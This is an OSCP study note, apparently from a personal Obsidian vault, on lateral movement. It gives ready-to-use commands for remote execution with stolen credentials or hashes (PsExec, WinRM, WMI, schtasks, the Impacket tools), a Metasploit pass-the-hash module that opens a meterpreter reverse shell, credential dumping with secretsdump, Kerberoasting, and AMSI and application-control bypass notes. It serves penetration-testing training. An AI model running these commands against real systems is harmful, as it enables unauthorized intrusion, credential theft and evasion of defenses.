---
title: Lateral movement and remote execution
description: Reuse valid credentials or hashes to run code on other hosts with native
  tooling and Impacket, plus AMSI/AV and application-control notes.
tags:
  - oscp
  - reference
  - lateral-movement
  - remote-execution
  - impacket
  - evasion
---

# Lateral movement and remote execution

> [!note] Scope of this page
> Syntax for reusing valid admin credentials (or a hash) to run commands on other in-scope hosts. [[OSCP/Reference/Pivoting|Port forwarding and tunneling]] gets your tools to the host; this page runs code once you can reach it. Pair with the [[OSCP/07-Pivoting/08-Pivoting-and-Lateral-Movement|pivoting technique note]] for the identity reasoning. Only in authorized scope per the rules of engagement.

Native, Microsoft-signed tooling is quieter than dropping new binaries. From Linux, Impacket is the attacker's PsExec equivalent and supports pass-the-hash everywhere.

## From Windows

### Establish an SMB session first (`net use`)

Most remote techniques need an authenticated SMB session.

```cmd
net use \\TargetComputer                            :: use current (SSO) creds
net use \\TargetComputer password /u:user           :: explicit creds
net use * \\TargetComputer\c$ password /u:user      :: map admin share to next free drive
net use \\TargetComputer /u:DOMAIN\user password
net use \\TargetComputer /del                        :: tear down (cleanup)
```

- `/u:user` username (`DOMAIN\user`), `*` auto-assign a drive letter, `c$` / `admin$` admin shares.

### WinRM (TCP 5985 / 5986)

```cmd
winrs -r:192.168.1.9 -u:domain\user -p:password command
```

```powershell
Invoke-Command -ComputerName HostName -Port 5985 -ScriptBlock { command }
Invoke-Command -ComputerName HostName -Port 5985 -Credential $cred -Authentication Negotiate -ScriptBlock { command }
Enter-PSSession -ComputerName HostName -Credential $cred    # interactive remote shell
```

- `winrs -r:` remote host, `-u:` / `-p:` creds. `Invoke-Command` runs a scriptblock remotely (SSO or `-Credential`); `Enter-PSSession` is interactive.

### Service control and WMI

```cmd
sc \\TargetComputer query                           :: query services remotely (after net use)
sc \\TargetComputer query schedule                  :: check the Task Scheduler service
wmic service where (displayname like "%whatever%") get name
wmic /node:host process call create "command"       :: remote process creation
```

### Four classic remote-exec options

1. **PsExec** (Sysinternals, Microsoft-signed; also in Metasploit).
2. **`at`** / **`schtasks`** — schedule a command (`schtasks` can run as SYSTEM).
3. **WMI / `wmic`** — remote process creation.
4. **WinRM** (above).

```cmd
schtasks /create /s host /ru SYSTEM /tn t /tr cmd.exe /sc onstart
```

### Sysinternals PsExec

```cmd
psexec [\\computer[,computer2[,...]] | @file] [options] "command arguments"
PsExec.exe -u DOMAIN\matt -p Password1 -accepteula -i \\1.2.3.4 hostname
PsExec.exe -u DOMAIN\matt -p Password1 -accepteula -i \\1.2.3.4 cmd    :: interactive remote shell
```

- `-u` / `-p` creds, `-accepteula` skips the first-run EULA prompt, `-i` relays I/O to your terminal, `@file` is a target list.
- Some AV flags PsExec because malware bundles it, so know the built-in alternatives and do not depend on it.

### Metasploit PsExec module (Pass-the-Hash)

```text
use exploit/windows/smb/psexec
set RHOSTS <target>
set SMBUser Administrator
set SMBPass <password-or-LM:NT-hash>    # a hash here = pass-the-hash
set PAYLOAD windows/meterpreter/reverse_tcp
exploit
```

- Opens an SMB session, writes a service binary, and runs the payload. `SMBPass` accepts a hash, so no cleartext is needed. See [[OSCP/Reference/Metasploit|Metasploit]].

## From Linux (living off the land)

From a Linux foothold, reach Windows/Linux targets with native tooling:

- `ssh user@host` and keys harvested from the box; `ssh -J` jump hosts; `-L` / `-R` / `-D` forwards for pivoting (see [[OSCP/Reference/Pivoting|Pivoting]]).
- `smbclient`, `rpcclient`, `crackmapexec` / `nxc`, `evil-winrm` (WinRM shell), `xfreerdp` / `rdesktop` for RDP.
- Impacket scripts (below) are the Linux PsExec equivalents.

## Impacket suite

Python toolkit (Fortra/SecureAuth) implementing SMB/MSRPC/WMI/Kerberos. Target format `domain/user:password@host`. Pass-the-hash everywhere via `-hashes LM:NT` (leave LM blank, `:NThash`).

### Remote execution

| Tool          | How it executes                        | Notes                                               |
|---------------|----------------------------------------|-----------------------------------------------------|
| `psexec.py`   | Service via RemComSvc                  | Fully interactive SYSTEM shell; noisiest            |
| `smbexec.py`  | Service that pipes cmd output over SMB | Semi-interactive; no RemComSvc binary dropped       |
| `atexec.py`   | Task Scheduler                         | Runs one command via a scheduled task               |
| `wmiexec.py`  | WMI (`Win32_Process`)                  | Semi-interactive; no binary dropped, quiet, popular |
| `dcomexec.py` | DCOM endpoints                         | `wmiexec` alternative via different DCOM objects    |

```bash
psexec.py DOMAIN/user:password@10.10.10.5
wmiexec.py DOMAIN/user@10.10.10.5 -hashes :<NThash>     # pass-the-hash (no password)
smbexec.py DOMAIN/user:password@10.10.10.5
atexec.py DOMAIN/user:password@10.10.10.5 "whoami"
```

### Credential and Kerberos

```bash
secretsdump.py domain/user:pass@10.10.10.5                            # dump SAM/LSA/NTDS
secretsdump.py domain/user:pass@10.10.10.5 -just-dc-user Administrator  # one DC account (DCSync-style)
GetUserSPNs.py domain/user:pass -request                             # Kerberoast: list SPNs + request TGS
getTGT.py / getST.py / ticketer.py                                   # request/forge Kerberos tickets
```

- `GetUserSPNs.py -request` pulls crackable TGS tickets (Kerberoasting), crack offline with Hashcat `-m 13100`. See [[OSCP/Reference/Active-Directory|Active Directory]] and [[OSCP/Reference/AD-Tools|AD tools]].

## AMSI and AV evasion

Goal: get code to run without the endpoint blocking it.

- **AMSI (Antimalware Scan Interface)** — Windows 10 / Server 2016+ feature that lets AV scan content at runtime, notably scripts (PowerShell, VBScript, JScript) and .NET, in userland and kernel.
- When a PowerShell process starts, `C:\Windows\System32\amsi.dll` is mapped in; `ScanContent()` returns `AMSI_RESULT_NOT_DETECTED` (benign) or `AMSI_RESULT_DETECTED` (blocked).
- **Fail-open design:** if initialization fails, AMSI sets `s_amsiInitFailed = True` and `ScanContent` returns "not detected." Bypasses target this: force init to fail, patch `amsi.dll` in memory, or neutralize `AmsiScanBuffer()`. (Matt Graeber's 2016 technique abused the init-failure path.)
- Takeaway: AMSI is a layer, not a guarantee. Defenders pair it with logging, application control, and EDR.

## Application control bypass (LOLBAS)

Application control (AppLocker/WDAC) blocks unapproved executables. Bypass by having an already-trusted, signed Microsoft binary run your code (living-off-the-land binaries, LOLBAS):

- **`MSBuild.exe`** — compiles and runs inline C# from an XML project file.
- Others: `regsvr32`, `rundll32`, `mshta`, `certutil`, `InstallUtil` — all signed, all abusable to execute or download code.
- Defense: WDAC in enforce mode with a tight allow-list, block known LOLBAS, constrained language mode for PowerShell, and script-block logging.

## Quick cheat sheet

```cmd
:: Windows lateral movement
net use * \\host\c$ /u:DOMAIN\admin password
winrs -r:host -u:DOMAIN\admin -p:pw cmd
PsExec.exe -u DOMAIN\admin -p pw -accepteula -i \\host cmd
wmic /node:host process call create "command"
schtasks /create /s host /ru SYSTEM /tn t /tr cmd.exe /sc onstart
```

```powershell
Invoke-Command -ComputerName host -Credential $cred -ScriptBlock { whoami }
Enter-PSSession -ComputerName host -Credential $cred
```

```bash
# Impacket (Linux) — all support -hashes LM:NT for pass-the-hash
wmiexec.py DOMAIN/admin@host -hashes :<NThash>
psexec.py DOMAIN/admin:pw@host
secretsdump.py DOMAIN/admin:pw@dc01 -just-dc
GetUserSPNs.py DOMAIN/user:pw -request          # Kerberoast -> hashcat -m 13100
```

> [!tip] Points to memorize
> `net use` before remote exec; PsExec `-accepteula -i`; MSF `windows/smb/psexec` with `SMBPass` set to a hash = pass-the-hash; Impacket `wmiexec.py` (no binary dropped) vs `psexec.py` (service); `-hashes LM:NT`; `GetUserSPNs.py -request` = Kerberoast.

## See also

- [[OSCP/Reference/Pivoting|Port forwarding and tunneling]] · [[OSCP/07-Pivoting/08-Pivoting-and-Lateral-Movement|Pivoting and lateral movement]]
- [[OSCP/Reference/Active-Directory|Active Directory commands]] · [[OSCP/Reference/AD-Tools|AD tools]] · [[OSCP/Reference/Metasploit|Metasploit]]
- [[OSCP/Reference/Credentials|Passwords and credential material]] · [[OSCP/Reference/00-Reference-Index|Reference index]]
